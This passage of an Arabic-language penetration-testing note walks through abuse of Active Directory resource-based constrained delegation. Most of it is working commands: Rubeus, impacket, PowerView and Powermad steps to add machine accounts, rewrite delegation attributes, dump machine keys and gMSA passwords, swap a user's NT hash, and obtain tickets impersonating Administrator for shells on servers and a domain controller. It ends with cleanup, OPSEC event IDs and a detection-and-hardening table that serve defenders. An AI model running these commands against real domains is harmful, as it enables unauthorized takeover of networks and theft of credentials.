rbcd.py -delegate-to 'TARGET$' -dc-ip <DC_IP> -action read 'domain.local/user:<password>'
nxc ldap <DC_IP> -d domain.local -u user -p '<password>' -M maq
```

```text
# BloodHound: edges زي GenericWrite / GenericAll / WriteAccountRestrictions على Computer
MATCH p=(u)-[:GenericWrite|GenericAll|WriteAccountRestrictions|AllowedToAct]->(c:Computer) RETURN p
```

## 3.2 كل الحالات: مين ينفع يكون الـ Delegating Principal؟

![RBCD – الحالات](images/diag-rbcd-cases.png)
*الـ KDC لازم يعرف يطلّع تذكرة لـ SVC$ في الـ S4U2Self ← يعني SVC$ لازم يكون عنده **SPN** أو اسمه **بينتهي بـ `$`** (أي computer / gMSA). لو يوزر عادي من غير SPN ← حيلة **SPN-less**.*

| الحالة | إنت متحكم في إيه | إزاي تجيب المفتاح | ملاحظات |
|---|---|---|---|
| **A** | جهاز إنت **أدمن** عليه | `sekurlsa::ekeys` ← AES256 لـ `HOST$` | الأسهل والأهدى |
| **B** | **جهاز جديد** (MAQ = 10) | إنت اللي حطيت الباسورد | محتاج MAQ > 0، إنشاء جهاز 🔴 |
| **C** | **يوزر عنده SPN** | Kerberoast + crack، dump، Shadow Credentials | زي A بالظبط |
| **D** | **يوزر من غير SPN** | باسورده / NT hash | ضيف SPN لو تقدر، وإلا **SPN-less** (بيبوّظ الحساب) |
| **E** | **gMSA** | تقرا `msDS-ManagedPassword` | اسمه بينتهي بـ `$` ← S4U2Self شغال |

## 3.3 الحالة A: جهاز إنت أدمن عليه

```powershell
# 1) ظبّط RBCD على الهدف (AD Module أو PowerView)
$comps = 'dcorp-student1$','dcorp-student2$'
Set-ADComputer -Identity dcorp-mgmt -PrincipalsAllowedToDelegateToAccount $comps
Set-DomainRBCD -Identity dcorp-mgmt -DelegateFrom 'dcorp-student1$|dcorp-student2$' -Verbose
Get-DomainRBCD

# 2) مفاتيح حساب جهازك (أدمن عليه) – لازم حساب دوميني (domain SID) مش local
SafetyKatz.exe "sekurlsa::ekeys" "exit"             # AES256 بتاع DCORP-STUDENTX$

# 3) S4U كـ Administrator على الهدف
Rubeus.exe s4u /user:dcorp-studentx$ /aes256:<AES256> /msdsspn:http/dcorp-mgmt /impersonateuser:administrator /ptt
winrs -r:dcorp-mgmt cmd.exe
```

📌 **الشرح:**
- ⚠️ `Set-ADComputer -PrincipalsAllowedToDelegateToAccount` بيعمل **overwrite** — في لاب مشترك ضيف كل أجهزة الطلبة، وفي engagement **سجّل القيمة الأصلية ورجّعها**.
- `http` ← WinRM. عايز SMB؟ `/msdsspn:cifs/dcorp-mgmt` أو `/altservice:cifs,host,http`.

## 3.4 الحالة B: جهاز جديد (MachineAccountQuota)

[![GitHub](https://img.shields.io/badge/GitHub-Kevin--Robertson%2FPowermad-181717?logo=github)](https://github.com/Kevin-Robertson/Powermad)

📌 **الفكرة:** مش أدمن على أي جهاز؟ أي domain user يقدر يضيف لحد **10 أجهزة** (`ms-DS-MachineAccountQuota`). إنت اللي بتحط الباسورد ← معاك المفتاح، والجهاز الجديد اسمه بينتهي بـ `$` وعنده SPNs.

```powershell
# 1) اعمل جهاز جديد (Powermad – عن طريق LDAP، بيتعمل بـ SPNs)
Import-Module .\Powermad.ps1
New-MachineAccount -MachineAccount FAKE01 -Password $(ConvertTo-SecureString '<Password>' -AsPlainText -Force) -Verbose
$ComputerSid = Get-DomainComputer FAKE01 -Properties objectsid | Select -Expand objectsid

# 2) ظبّط RBCD: الطريقة السهلة (AD Module)
Set-ADComputer -Identity TARGET -PrincipalsAllowedToDelegateToAccount FAKE01$

# 2-بديل) الطريقة الـ raw (PowerView): ابني security descriptor فيه SID الجهاز الجديد
$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$($ComputerSid))"
$SDBytes = New-Object byte[] ($SD.BinaryLength); $SD.GetBinaryForm($SDBytes, 0)
Get-DomainComputer TARGET | Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}

# تأكيد
$RawBytes = Get-DomainComputer TARGET -Properties 'msds-allowedtoactonbehalfofotheridentity' | select -expand msds-allowedtoactonbehalfofotheridentity
(New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList $RawBytes, 0).DiscretionaryAcl

# 3) حوّل الباسورد لـ hash وعمل S4U
Rubeus.exe hash /password:'<Password>' /user:FAKE01$ /domain:domain.local
Rubeus.exe s4u /user:FAKE01$ /rc4:<RC4> /impersonateuser:Administrator /msdsspn:cifs/target.domain.local /altservice:cifs,host,http,ldap /ptt
dir \\target.domain.local\c$
```

```bash
# Linux (impacket)
addcomputer.py -computer-name 'FAKE01$' -computer-pass '<Password>' -dc-host <DC> -domain-netbios DOMAIN 'domain.local/user:<password>'
rbcd.py -delegate-from 'FAKE01$' -delegate-to 'TARGET$' -dc-ip <DC_IP> -action write 'domain.local/user:<password>'
getST.py -spn 'cifs/target.domain.local' -impersonate Administrator -dc-ip <DC_IP> 'domain.local/FAKE01$:<Password>'
export KRB5CCNAME=Administrator@cifs_target.domain.local@DOMAIN.LOCAL.ccache
wmiexec.py -k -no-pass domain.local/Administrator@target.domain.local
```

> 🧪 **سيناريو من GOAD: `stannis.baratheon` عنده GenericWrite على `kingslanding` (DC)**
> مفيش جهاز إحنا أدمن عليه ← `addcomputer.py -computer-name 'rbcd$'` بـ `stannis.baratheon` ← `rbcd.py -delegate-from 'rbcd$' -delegate-to 'kingslanding$' -action write` ← `getST.py -spn 'cifs/kingslanding.sevenkingdoms.local' -impersonate Administrator 'sevenkingdoms.local/rbcd$:<pass>'` ← `wmiexec.py -k -no-pass @kingslanding` = **shell على الـ DC** 👑 ← cleanup: `rbcd.py -action flush` و `addcomputer.py -delete`.

🕵️ **OPSEC:** 🔴 إنشاء computer account = **Event 4741** وملحوظ جدًا. لو `MachineAccountQuota = 0` ← الحالة دي مقفولة (استخدم A أو C أو D أو E).

## 3.5 الحالة C: يوزر عنده SPN

📌 **الفكرة:** أي يوزر عنده SPN (حساب خدمة زي `svc_sql`) ينفع يكون الـ delegating principal **زي الجهاز بالظبط** — محتاج بس الـ NT hash أو AES بتاعه.

```powershell
Rubeus.exe s4u /user:svc_sql /rc4:<NT hash> /impersonateuser:Administrator /msdsspn:cifs/target.domain.local /ptt
```

```bash
getST.py -spn 'cifs/target.domain.local' -impersonate Administrator -hashes :<NT> 'domain.local/svc_sql'
```

> 🧪 **مثال تطبيقي:** عملنا **Kerberoast** وكسرنا باسورد `svc_sql` ← MAQ = 0 ومفيش جهاز إحنا أدمن عليه ← بس معانا GenericWrite على `FS01` ← `Set-ADComputer FS01 -PrincipalsAllowedToDelegateToAccount svc_sql` ← `Rubeus s4u /user:svc_sql /rc4:<hash> /impersonateuser:Administrator /msdsspn:cifs/fs01 /ptt` ← `dir \\fs01\c$` ✅

## 3.6 الحالة D: يوزر من غير SPN

### الطريق 1 (النظيف): ضيفله SPN ← يبقى حالة C

لو عندك **GenericWrite / WriteProperty** على اليوزر ده نفسه، اكتب له SPN وهمي (لازم يكون unique في الدومين):

```powershell
Set-DomainObject -Identity lowuser -Set @{serviceprincipalname='nonexistent/RBCD01'} -Verbose     # PowerView
Set-ADUser -Identity lowuser -ServicePrincipalNames @{Add='nonexistent/RBCD01'}                   # AD Module
# بعد الهجوم: امسحه
Set-DomainObject -Identity lowuser -Clear serviceprincipalname
```

### الطريق 2: SPN-less RBCD (James Forshaw – 2022) ⚠️ بيبوّظ الحساب

📌 **المشكلة:** S4U2Self ليوزر من غير SPN بيفشل بـ `KDC_ERR_S_PRINCIPAL_UNKNOWN` (الـ KDC مش عارف يشفّر التذكرة بإيه).
📌 **الحل:**
1. استخدم **U2U** (User-to-User) مع الـ S4U2Self ← التذكرة بتتشفّر بالـ **session key بتاع الـ TGT** بدل مفتاح الخدمة ← تعدّي من غير SPN.
2. بس الـ S4U2Proxy هيفشل (`KDC_ERR_BADOPTION`) لأن الـ KDC بيحاول يفك التذكرة بالـ **NT hash** بتاع اليوزر.
3. **الحيلة:** غيّر الـ **NT hash** بتاع اليوزر لـ **session key** بتاع الـ TGT (RC4) ← دلوقتي الاتنين نفس القيمة ← الـ S4U2Proxy ينجح.

![SPN-less RBCD](images/diag-rbcd-spnless.png)
*(1) TGT بالـ NT hash (session key = RC4) ← (2) اقرا الـ session key ← (3) غيّر NT hash اليوزر = الـ session key ← (4) S4U2Self + U2U ← (5-6) S4U2Proxy ← (7) الوصول ← (8) رجّع الـ hash.*

[![GitHub](https://img.shields.io/badge/GitHub-jarnovandenbrink%2FgetSPNless-181717?logo=github)](https://github.com/jarnovandenbrink/getSPNless)

```bash
# 0) الهدف لازم يكون فيه SID بتاع lowuser في msDS-AllowedToActOnBehalfOfOtherIdentity
rbcd.py -delegate-from 'lowuser' -delegate-to 'TARGET$' -dc-ip <DC_IP> -action write 'domain.local/attacker:<password>'
# 1) TGT بالـ NT hash (عشان الـ session key يطلع RC4)
getTGT.py -hashes :$(pypykatz crypto nt '<lowuser password>') 'domain.local/lowuser'
# 2) اقرا الـ session key
describeTicket.py lowuser.ccache | grep 'Ticket Session Key'
# 3) غيّر NT hash اليوزر = الـ session key
changepasswd.py -newhashes :<TGTSessionKey> 'domain.local/lowuser:<password>'@<DC>
# 4) S4U2Self + U2U + S4U2Proxy
KRB5CCNAME=lowuser.ccache getST.py -u2u -impersonate Administrator -spn 'cifs/target.domain.local' -k -no-pass 'domain.local/lowuser'
# 5) رجّع الـ hash القديم
changepasswd.py -hashes :<TGTSessionKey> -newhashes :<OldNTHash> 'domain.local/lowuser'@<DC>

# أو كله في أمر واحد
python3 getSPNless.py -spn cifs/DC01.domain.local -dc-ip <DC_IP> -impersonate Administrator 'domain.local/lowuser:<password>'
```

📌 **الشرح والقيود:**
- **لازم RC4 يكون مسموح** على الـ DC. Synacktiv لقوا إن على **DCs Server 2022 / 2025** الطلب بيترفض بـ `KDC_ERR_ETYPE_NOSUPP` والهجوم **غالبًا مش هينفع**.
- الحساب **بيتبوّظ**: اليوزر مش هيقدر يعمل logon لحد ما ترجّع الـ hash (ومحتاج الباسورد القديم؛ ومفاتيح الـ **AES** مش بترجع غير بـ reset حقيقي). سياسة **minimum password age** ممكن تمنعك ترجّعه ← استخدم **حساب تضحية**.
- **Windows:** المصادر بتوثّق الخطوات دي بـ impacket بس. على Windows تقدر تقرا الـ session key بـ `Rubeus.exe describe /ticket:<TGT>` وتغيّر الـ NT hash بـ mimikatz `lsadump::changentlm`، بس دعم **U2U في `Rubeus s4u`** مش متأكد منه في المصادر ← الأسهل تشغّل impacket عن طريق proxy/SOCKS.
- **أحسن بديل لو ينفع:** Shadow Credentials (لو فيه ADCS/PKINIT) أو الطريق 1.

> 🧪 **مثال تطبيقي:** معانا باسورد `lowuser` (من password spray) وعنده **GenericWrite** على `WEB01`، والـ **MAQ = 0** ومفيش ADCS ← مفيش جهاز ولا SPN ← `rbcd.py -delegate-from lowuser -delegate-to WEB01$` ← `getSPNless.py -spn cifs/WEB01.domain.local -impersonate Administrator` ← `smbclient.py -k` على `WEB01` ✅ ← رجّعنا الـ NT hash القديم بـ `changepasswd.py`.

## 3.7 الحالة E: gMSA

[![GitHub](https://img.shields.io/badge/GitHub-rvazarkar%2FGMSAPasswordReader-181717?logo=github)](https://github.com/rvazarkar/GMSAPasswordReader)
[![GitHub](https://img.shields.io/badge/GitHub-MichaelGrafnetter%2FDSInternals-181717?logo=github)](https://github.com/MichaelGrafnetter/DSInternals)

📌 **الفكرة:** حساب الـ **gMSA** اسمه بينتهي بـ `$` (زي الأجهزة) ← الـ S4U2Self بيشتغل عليه حتى من غير SPN. لو تقدر تقرا باسورده (إنت في `PrincipalsAllowedToRetrieveManagedPassword`) ← معاك الـ NT hash ← استخدمه كـ delegating principal.

```powershell
# 1) اقرا الباسورد وحوّله لـ NT hash
GMSAPasswordReader.exe --accountname gmsa_svc
$blob = (Get-ADServiceAccount -Identity gmsa_svc -Properties msDS-ManagedPassword).'msDS-ManagedPassword'
(ConvertFrom-ADManagedPasswordBlob $blob).SecureCurrentPassword | ConvertTo-NTHash     # DSInternals

# 2) ظبّط RBCD من الـ gMSA للهدف
Set-ADComputer -Identity TARGET -PrincipalsAllowedToDelegateToAccount 'gmsa_svc$'

# 3) S4U
Rubeus.exe s4u /user:gmsa_svc$ /rc4:<NT hash> /impersonateuser:Administrator /msdsspn:cifs/target.domain.local /ptt
```

```bash
# Linux
gMSADumper.py -u user -p '<password>' -d domain.local
getST.py -spn 'cifs/target.domain.local' -impersonate Administrator -hashes :<NT> 'domain.local/gmsa_svc$'
```

📌 **الشرح:** الـ "اسم بينتهي بـ `$`" ده من The Hacker Recipes (الـ KDC بيطلّع تذاكر للحسابات دي). المصادر اللي قريتها مافيهاش مثال gMSA صريح — جرّبه في اللاب قبل ما تعتمد عليه، والبديل المضمون: الـ gMSA غالبًا عليه SPNs أصلًا (حالة C).

> 🧪 **مثال تطبيقي:** `webadmins` group عندها **ReadGMSAPassword** على `gmsa_web$` وإحنا عضو فيها، ومعانا **GenericWrite** على `APP01` ← `GMSAPasswordReader` ← NT hash ← `Set-ADComputer APP01 -PrincipalsAllowedToDelegateToAccount gmsa_web$` ← `Rubeus s4u /user:gmsa_web$ /rc4:<hash> /impersonateuser:Administrator /msdsspn:http/app01 /ptt` ← `winrs -r:app01` ✅

## 3.8 الـ Write بتاعك على إيه؟ (Computer / User / gMSA)

![الـ Write على أنواع الـ objects](images/diag-rbcd-write-targets.png)
*نفس الـ GenericWrite بيدّيك حاجات مختلفة حسب نوع الـ object المستهدف.*

| الـ Write على | تعمل إيه | النتيجة |
|---|---|---|
| **Computer** | RBCD (3.3–3.7) — أو Shadow Credentials ← hash الجهاز ← S4U2Self `/self` | **أدمن على الجهاز** |
| **User عنده SPN** | RBCD **على اليوزر نفسه** (`Set-ADUser -PrincipalsAllowedToDelegateToAccount`) | تذاكر كـ Administrator **للخدمات اللي شغالة بالحساب ده** (مثلًا `MSSQLSvc` ← sysadmin) |
|  | Shadow Credentials / Kerberoast | مفتاحه ← تستخدمه كـ delegating principal (حالة C) |
| **User من غير SPN** | ضيفله SPN ← **Targeted Kerberoast** | باسورده لو ضعيف |
|  | Shadow Credentials ← NT hash | تستخدمه في حالة D (أو ضيف SPN ← حالة C) |
| **gMSA** | ادّي نفسك صلاحية القراءة (`Set-ADServiceAccount -PrincipalsAllowedToRetrieveManagedPassword`) | باسورده ← حالة E، أو أي حاجة الحساب ده أدمن عليها |
|  | RBCD **على الـ gMSA** (`Set-ADServiceAccount -PrincipalsAllowedToDelegateToAccount`) | تذاكر كـ Administrator للخدمات اللي شغالة بالـ gMSA |

```powershell
# RBCD على user عنده SPN (مثلًا svc_sql شغّال بيه MSSQL)
Set-ADUser -Identity svc_sql -PrincipalsAllowedToDelegateToAccount 'FAKE01$'
Rubeus.exe s4u /user:FAKE01$ /rc4:<hash> /impersonateuser:Administrator /msdsspn:MSSQLSvc/sql01.domain.local:1433 /ptt

# gMSA: ادّي نفسك صلاحية قراءة الباسورد (محتاج Write على msDS-GroupMSAMembership)
Set-ADServiceAccount -Identity gmsa_web -PrincipalsAllowedToRetrieveManagedPassword 'attacker'

# Targeted Kerberoast: SPN مؤقت ← اطلب الـ hash ← امسح الـ SPN
Set-DomainObject -Identity victim -Set @{serviceprincipalname='nonexistent/BLAH'}
Rubeus.exe kerberoast /user:victim /nowrap
Set-DomainObject -Identity victim -Clear serviceprincipalname
```

📌 **الشرح:** RBCD على **user / gMSA** بيدّيك وصول للخدمات اللي **الـ SPN بتاعها مسجّل على الحساب ده بس** (مش أدمن على جهاز). Shadow Credentials تفاصيلها في نوتة **AD-Privilege-Escalation** (قسم 6).

> 🧪 **مثال تطبيقي:** BloodHound بيقول `helpdesk` عنده **GenericWrite** على `svc_sql` (شغّال بيه MSSQL على `SQL01`، وعنده SPN `MSSQLSvc/sql01...`) ← بدل Kerberoast (باسورده قوي)، عملنا RBCD على `svc_sql` من جهاز إحنا أدمن عليه ← `s4u /msdsspn:MSSQLSvc/sql01.domain.local:1433 /impersonateuser:Administrator` ← دخلنا SQL كـ **sysadmin** ← `xp_cmdshell` ← shell على `SQL01`.

## 3.9 Cleanup (مهم في أي engagement)

```powershell
# PowerView
Get-DomainComputer TARGET | Set-DomainObject -Clear 'msds-allowedtoactonbehalfofotheridentity'
# AD Module (أو رجّع القيمة الأصلية اللي سجّلتها)
Set-ADComputer -Identity TARGET -PrincipalsAllowedToDelegateToAccount $null
```

```bash
rbcd.py -delegate-from 'FAKE01$' -delegate-to 'TARGET$' -dc-ip <DC_IP> -action remove 'domain.local/user:<password>'
rbcd.py -delegate-to 'TARGET$' -dc-ip <DC_IP> -action flush 'domain.local/user:<password>'
addcomputer.py -computer-name 'FAKE01$' -delete -dc-ip <DC_IP> 'domain.local/user:<password>'   # لو عندك صلاحية الحذف
```

📌 **الشرح:** الجهاز اللي عملته بـ MAQ **إنت مش هتقدر تمسحه غالبًا** (محتاج صلاحيات أعلى) — سجّله وبلّغ العميل يمسحه. ولو استخدمت SPN-less ← رجّع الـ NT hash.

## 3.10 الأخطاء ومعناها

| الخطأ | المعنى | الحل |
|---|---|---|
| `KDC_ERR_S_PRINCIPAL_UNKNOWN` | الـ delegating principal مالوش SPN ومش `$` | استخدم جهاز / ضيف SPN / SPN-less (U2U) |
| `KDC_ERR_BADOPTION` | اليوزر المنتحَل في **Protected Users** أو "sensitive"، أو Constrained **Kerberos only**، أو حسابك مش في الـ attribute | انتحل يوزر تاني (أو `DC$`)، حيلة 2.5، اتأكد من `Get-DomainRBCD` |
| `KDC_ERR_ETYPE_NOSUPP` | RC4 مقفول (مهم في SPN-less على 2022/2025) | استخدم AES / طريقة تانية |
| `KRB_AP_ERR_MODIFIED` | التذكرة متشفّرة بمفتاح غير مفتاح الخدمة الفعلي (hostname غلط، أو `altservice` لخدمة شغالة بحساب تاني) | استخدم الـ FQDN الصح وخدمة على نفس الحساب |

🕵️ **OPSEC (RBCD):** 🟡 تعديل `msDS-AllowedToActOnBehalfOfOtherIdentity` = **Event 5136** (لو فيه SACL)، إنشاء جهاز = **4741** 🔴، تغيير NT hash في SPN-less = **4723/4724** 🔴. الـ S4U نفسه (4769) شكله طبيعي نسبيًا.

---

# 🛡️ الكشف والحماية

| الهجوم | الكشف | الحماية |
|---|---|---|
| **Unconstrained** | 4624 من حساب DC على سيرفر عادي، `Rubeus monitor`، coercion (MDI) | ماتستخدمهوش (حوّل لـ Constrained/RBCD)، **اقفل Print Spooler على الـ DCs**، اعتبر السيرفرات دي **Tier 0** |
| **Constrained** | 4769 فيها S4U لحسابات حساسة، `/altservice` | قلّل `msDS-AllowedToDelegateTo`، ممنوع delegation لخدمات على الـ DCs، gMSA / باسوردات قوية |
| **RBCD** | 5136 على `msDS-AllowedToActOnBehalfOfOtherIdentity`، 4741، 4723/4724 | `ms-DS-MachineAccountQuota = 0`، راجع ACLs الـ Write على الأجهزة واليوزرز، اقفل RC4 |
| **كلهم** | — | **Protected Users** و "**Account is sensitive and cannot be delegated**" لكل حسابات الأدمنز |

**🔒 Protected Users group** (من Server 2012 R2 Domain Functional Level): الحسابات فيه **مينفعش تتعمل لها delegation**، وكمان:
- مش بتعمل authentication بـ **CredSSP** (الباسورد مش بيتكيّش حتى لو "Allow delegating default credentials" مفعّل).
- مفيش **WDigest** (الباسورد clear-text مش بيتخزّن).
- مفيش **NTLM** (الـ NTOWF مش بيتكيّش).
- مفيش **Kerberos long-term keys** متكيّشة (DES / RC4 ممنوعين).
- مفيش **offline sign-in** (cached verifier مش بيتعمل).

⚠️ حسب The Hacker Recipes: حساب **Administrator (RID 500)** ممكن يتعمل له delegation **حتى لو في Protected Users** — اعمل حسابات أدمن منفصلة وحطها في الجروب، وفعّل "sensitive" على الـ RID 500.

---

# 📚 المراجع

- [The Hacker Recipes – Unconstrained](https://www.thehacker.recipes/ad/movement/kerberos/delegations/unconstrained) · [Constrained](https://www.thehacker.recipes/ad/movement/kerberos/delegations/constrained) · [RBCD](https://www.thehacker.recipes/ad/movement/kerberos/delegations/rbcd)
- [dirkjanm – Relaying Kerberos: unconstrained delegation abuse toolkit (krbrelayx)](https://dirkjanm.io/krbrelayx-unconstrained-delegation-abuse-toolkit/)
- [Elad Shamir – Wagging the Dog: Abusing RBCD](https://shenaniganslabs.io/2019/01/28/Wagging-the-Dog.html)
- [James Forshaw – Exploiting RBCD using a normal user (SPN-less)](https://www.tiraniddo.dev/2022/05/exploiting-rbcd-using-normal-user.html)
- [Synacktiv – Exploring cross-domain & cross-forest RBCD (part 2)](https://synacktiv.com/en/publications/exploring-cross-domain-cross-forest-rbcd-part-2)
- [mayfly – GOADv2 pwning part 10 (Delegations)](https://mayfly277.github.io/posts/GOADv2-pwning-part10/)
- [NetSPI – CVE-2020-17049 Bronze Bit (theory)](https://www.netspi.com/blog/technical-research/network-pentesting/cve-2020-17049-kerberos-bronze-bit-attack-theory/)
- [ired.team – Unconstrained delegation](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation) · [RBCD](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/resource-based-constrained-delegation-ad-computer-object-take-over-and-privilged-code-execution)
- [adsecurity – Unconstrained delegation](https://adsecurity.org/?p=1667)
- [harmj0y – RBCD computer takeover (gist)](https://gist.github.com/HarmJ0y/<NTLM_HASH>)
- [decoder – Donkey's guide to RBCD](https://decoder.cloud/2019/03/20/donkeys-guide-to-resource-based-constrained-delegation-from-standard-user-to-da/)
- [Compass Security – Kerberos Deep Dive: Constrained Delegation (PDF)](https://www.compass-security.com/fileadmin/Research/Presentations/2025_05_Kerberos_Deep_Dive_P5_Constrained_Delegation.pdf) · [RBCD (PDF)](https://www.compass-security.com/fileadmin/Research/Presentations/2025_06_Kerberos_Deep_Dive_P6_RBCD.pdf)
- [pentestlab – Unconstrained delegation](https://pentestlab.blog/2022/03/21/unconstrained-delegation/)
- [HackTricks – Unconstrained](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/unconstrained-delegation.html) · [Constrained](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/constrained-delegation.html) · [RBCD](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/resource-based-constrained-delegation.html)

